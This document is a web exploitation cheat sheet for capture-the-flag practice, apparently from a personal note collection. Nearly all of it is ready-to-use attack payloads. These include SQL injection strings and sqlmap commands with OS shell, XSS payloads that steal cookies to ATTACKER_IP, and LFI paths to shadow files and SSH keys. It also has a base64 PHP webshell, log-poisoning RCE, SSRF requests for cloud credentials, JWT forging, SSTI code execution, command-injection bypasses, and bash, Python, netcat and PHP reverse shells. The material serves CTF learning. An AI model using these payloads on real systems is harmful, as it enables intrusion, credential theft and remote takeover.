# 🌐 Web Exploitation Master

> Back to [[../00-INDEX/CTF-MASTER-INDEX|Master Index]]
> Related: [[../01-Recon/Recon-Master]] | [[../03-Crypto/Crypto-Master]]

---

## Sub-Pages

- [[SQLi-Cheatsheet]] — SQL Injection (manual + sqlmap)
- [[XSS-CSRF-Cheatsheet]] — Cross-Site Scripting
- [[Webhooks]] -
- [[LFI-RFI-Cheatsheet]] — File Inclusion
- [[SSRF-Cheatsheet]] — Server-Side Request Forgery
- [[JWT-Cheatsheet]] — JSON Web Token attacks
- [[SSTI-Cheatsheet]] — Server-Side Template Injection
- [[IDOR-Cheatsheet]] — Insecure Direct Object Reference
- [[Command-Injection-Cheatsheet]] — OS Command Injection

---

## 🧠 Web Mindset

Web is the most common CTF category. Think in layers:
1. **Recon first** → [[../01-Recon/Recon-Master]]
2. **Read source** → Ctrl+U, DevTools, curl with `-v`
3. **Check all inputs** → Every field, parameter, header, cookie
4. **Think like a developer** → What shortcuts did they take?

---

## ⚡ Web Quick Checklist

```
[ ] View page source (Ctrl+U)
[ ] Check robots.txt and sitemap.xml
[ ] Inspect cookies (HttpOnly? Secure? JWT?)
[ ] Check all HTTP headers (Server, X-Powered-By, etc.)
[ ] Try common paths: /admin, /login, /api, /debug, /backup
[ ] Look at JavaScript files for API keys, endpoints, logic
[ ] Try default credentials: admin/admin, admin/password
[ ] Check for parameter in URL — try to manipulate it
[ ] Run gobuster/ffuf in background
[ ] Check for comment-out flags in HTML
```

---

## SQL Injection

### Detection

```
' 
"
1' OR '1'='1
1" OR "1"="1
1 OR 1=1
1' AND '1'='1
' OR 1=1--
' OR 1=1#
```

### UNION-Based (Extract Data)

```sql
-- Find number of columns
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--   ← error means 2 columns

-- Find which columns are visible
' UNION SELECT NULL,NULL--
' UNION SELECT 'a',NULL--
' UNION SELECT NULL,'a'--

-- Extract database info
' UNION SELECT database(),NULL--
' UNION SELECT user(),NULL--
' UNION SELECT version(),NULL--

-- Extract tables
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=database()--

-- Extract columns
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--

-- Extract data
' UNION SELECT username,password FROM users--
```

### Blind Boolean-Based

```sql
-- True condition (page loads normally)
' AND 1=1--
' AND (SELECT 1 FROM users LIMIT 1)=1--

-- Extract char by char
' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='a'--
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64--
```

### sqlmap (Automated)

```bash
# Basic scan
sqlmap -u "http://TARGET/page.php?id=1"

# POST request
sqlmap -u "http://TARGET/login" --data="username=admin&password=test" --dbs

# With cookie
sqlmap -u "http://TARGET/page.php?id=1" --cookie="session=abc123"

# Enumerate databases
sqlmap -u "http://TARGET/page.php?id=1" --dbs

# Enumerate tables
sqlmap -u "http://TARGET/page.php?id=1" -D database_name --tables

# Dump table
sqlmap -u "http://TARGET/page.php?id=1" -D database_name -T users --dump

# OS shell (if vulnerable)
sqlmap -u "http://TARGET/page.php?id=1" --os-shell

# Burp request file
sqlmap -r request.txt --level=5 --risk=3
```

---

## XSS (Cross-Site Scripting)

### Basic Payloads

```html
<script>alert(1)</script>
<script>alert(document.cookie)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
"><script>alert(1)</script>
'><script>alert(1)</script>
javascript:alert(1)
```

### WAF Bypass

```html
<ScRiPt>alert(1)</ScRiPt>
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<svg/onload=alert`1`>
<script>eval(atob('YWxlcnQoMSk='))</script>
```

### Cookie Stealing

```html
<script>fetch('http://ATTACKER_IP/?c='+document.cookie)</script>
<script>new Image().src='http://ATTACKER_IP/?c='+document.cookie</script>
```

---

## LFI (Local File Inclusion)

### Detection

```
?page=about
?file=home
?path=index
?view=content
```

### Basic LFI

```
?page=../../../etc/passwd
?page=....//....//....//etc/passwd
?page=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd
?page=..%2F..%2F..%2Fetc%2Fpasswd
?page=php://filter/convert.base64-encode/resource=index.php
```

### PHP Wrappers

```
# Read PHP source
?page=php://filter/read=convert.base64-encode/resource=config.php

# Execute code
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=

# Expect wrapper (RCE if enabled)
?page=expect://id
```

### Useful Files to Read (Linux)

```
/etc/passwd
/etc/shadow
/etc/hosts
/etc/crontab
/proc/self/environ
/proc/self/cmdline
/var/www/html/config.php
/home/user/.ssh/id_rsa
/var/log/apache2/access.log   ← Log poisoning possible
/var/log/auth.log
```

### Log Poisoning → RCE

```bash
# 1. Inject PHP into User-Agent
curl -A "<?php system(\$_GET['cmd']); ?>" http://TARGET

# 2. Include the log with cmd
http://TARGET/?page=../../../../var/log/apache2/access.log&cmd=id
```

---

## SSRF (Server-Side Request Forgery)

### Basic Detection

```
# Look for parameters that fetch URLs
?url=https://example.com
?image=https://example.com/img.png
?webhook=http://example.com
?redirect=https://example.com
?path=https://example.com/file
```

### Payloads

```
# Internal localhost
?url=http://localhost
?url=http://127.0.0.1
?url=http://0.0.0.0
?url=http://[::1]

# Cloud metadata (AWS)
?url=http://169.254.169.254/latest/meta-data/
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Cloud metadata (GCP)
?url=http://metadata.google.internal/computeMetadata/v1/

# Internal network scanning
?url=http://192.168.1.1
?url=http://10.0.0.1
```

### SSRF Filter Bypass

```
http://127.0.0.1 → http://0x7f000001 (hex)
http://127.0.0.1 → http://2130706433 (decimal)
http://127.0.0.1 → http://127.1 (shorthand)
http://localhost  → http://localtest.me (resolves to 127.0.0.1)
```

---

## JWT Attacks

### Decode JWT

```bash
# JWT format: header.payload.signature (base64url)
echo "eyJhbGciOiJIUzI1NiJ9" | base64 -d
# Or use jwt.io website

# With python
python3 -c "import base64,json; print(json.loads(base64.b64decode('eyJhbGciOiJIUzI1NiJ9'+'==').decode()))"
```

### Attack 1: None Algorithm

```python
import base64, json

# Modify header to alg: none
header = {"alg": "none", "typ": "JWT"}
payload = {"user": "admin", "role": "admin"}

def b64url(data):
    return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b'=').decode()

token = f"{b64url(header)}.{b64url(payload)}."
print(token)
```

### Attack 2: Weak Secret (Brute Force)

```bash
# hashcat
hashcat -a 0 -m 16500 <JWT_TOKEN> /usr/share/wordlists/rockyou.txt

# john
john --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt --format=HMAC-SHA256
```

### Attack 3: jwttool

```bash
pip install jwt_tool
# https://github.com/ticarpi/jwt_tool

# Crack secret
python3 jwt_tool.py JWT_TOKEN -C -d wordlist.txt

# Exploit none alg
python3 jwt_tool.py JWT_TOKEN -X a

# Key confusion RS256→HS256
python3 jwt_tool.py JWT_TOKEN -X k -pk public.pem
```

---

## SSTI (Server-Side Template Injection)

### Detection Payloads

```
{{7*7}}         → 49 (Jinja2/Twig)
${7*7}          → 49 (FreeMarker/Thymeleaf)
<%= 7*7 %>      → 49 (ERB/EJS)
#{7*7}          → 49 (Pebble)
*{7*7}          → 49 (Spring)
```

### Jinja2 (Python) RCE

```python
# Basic RCE
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# Access builtins
{{''.__class__.__mro__[1].__subclasses__()}}

# List files
{{config.__class__.__init__.__globals__['os'].popen('ls').read()}}

# Read file
{{config.__class__.__init__.__globals__['open']('/etc/passwd').read()}}
```

### Twig (PHP) RCE

```php
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

# Or
{{['id']|filter('system')}}
```

---

## Command Injection

### Detection

```
; id
| id
|| id
& id
&& id
`id`
$(id)
```

### Real Payloads

```bash
# Semicolon separator
127.0.0.1; cat /etc/passwd

# Pipe
127.0.0.1 | cat /etc/passwd

# Subshell
127.0.0.1 $(cat /etc/passwd)

# Backtick
127.0.0.1 `cat /etc/passwd`

# Logical AND
127.0.0.1 && whoami

# Logical OR (runs if first fails)
aaaaaa || whoami
```

### Bypass Filters

```bash
# Space bypass
cat${IFS}/etc/passwd
cat</etc/passwd

# Quote bypass
c'a't /etc/passwd
w"h"o"a"m"i

# Newline bypass
%0a id

# Encoding
$(printf "\x63\x61\x74 /etc/passwd")
```

---

## Reverse Shells

```bash
# Generate at https://www.revshells.com

# Listener (your machine)
nc -lvnp 4444

# Bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Python3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Netcat
nc -e /bin/sh ATTACKER_IP 4444

# PHP
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

### Upgrade Shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## IDOR (Insecure Direct Object Reference)

```bash
# Classic: change ID in URL
GET /api/user/1234 → /api/user/1235

# Base64 encoded IDs
echo "user_1234" | base64  → dXNlcl8xMjM0

# Hash-based (try to predict)
echo -n "user1234" | md5sum

# ffuf to enumerate
ffuf -u http://TARGET/api/user/FUZZ -w <(seq 1 10000) -fc 404 -mc 200
```

---

## Burp Suite Key Features

```
Proxy  → Intercept and modify requests
Repeater → Resend and tweak requests manually
Intruder → Automated fuzzing
Decoder → Encode/decode data
Comparer → Diff two responses
```

### Useful Burp Tricks

```
# Send to Repeater: Ctrl+R
# Send to Intruder: Ctrl+I
# Search in response: Ctrl+F
# Save request to file: Right-click → Save item

# In Intruder — Sniper mode: one payload, one position
# In Intruder — Cluster Bomb: multiple payloads, multiple positions
```

---

## 🔗 Continue to...

- [[SQLi-Cheatsheet]] — SQL Injection deep dive
- [[JWT-Cheatsheet]] — JWT attack guide
- [[SSTI-Cheatsheet]] — Template injection payloads
- [[../03-Crypto/Crypto-Master]] — If you find encrypted data
- [[../10-Methodology/CTF-Methodology]] — General workflow
